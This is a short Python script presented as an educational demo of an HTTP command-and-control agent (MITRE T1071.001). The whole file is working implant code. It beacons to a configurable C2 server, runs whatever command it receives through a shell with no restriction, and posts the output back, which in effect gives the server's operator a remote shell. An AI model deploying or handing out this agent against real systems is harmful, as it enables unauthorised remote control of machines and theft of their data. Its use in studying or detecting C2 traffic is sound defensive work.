#!/usr/bin/env python3
"""
T1071.001 – HTTP C2 Agent (Educational Demo)
Polls C2 server for tasks, executes them, posts results back.
"""
import requests, subprocess, time, json, os, sys

C2_URL = os.environ.get("C2_URL", "http://localhost:8080")
SLEEP  = int(os.environ.get("SLEEP_INTERVAL", "5"))

def beacon():
    try:
        r = requests.get(f"{C2_URL}/beacon", timeout=5)
        return r.json().get("task")
    except: return None

def run_task(task):
    cmd = task.get("cmd","")
    if not cmd or cmd == "whoami": cmd = "id"
    try:
        out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT,
                                      timeout=30).decode(errors='replace')
    except Exception as e: out = f"ERROR: {e}"
    return {"id": task.get("id","?"), "cmd": cmd, "output": out}

def post_result(result):
    try:
        requests.post(f"{C2_URL}/results", json=result, timeout=5)
    except: pass

if __name__ == '__main__':
    print(f"[*] HTTP C2 Agent — beaconing to {C2_URL} every {SLEEP}s")
    while True:
        task = beacon()
        if task and task.get("cmd") != "whoami":
            print(f"[+] Task received: {task}")
            result = run_task(task)
            post_result(result)
            print(f"[*] Result posted: {result['output'][:80]}")
        time.sleep(SLEEP)
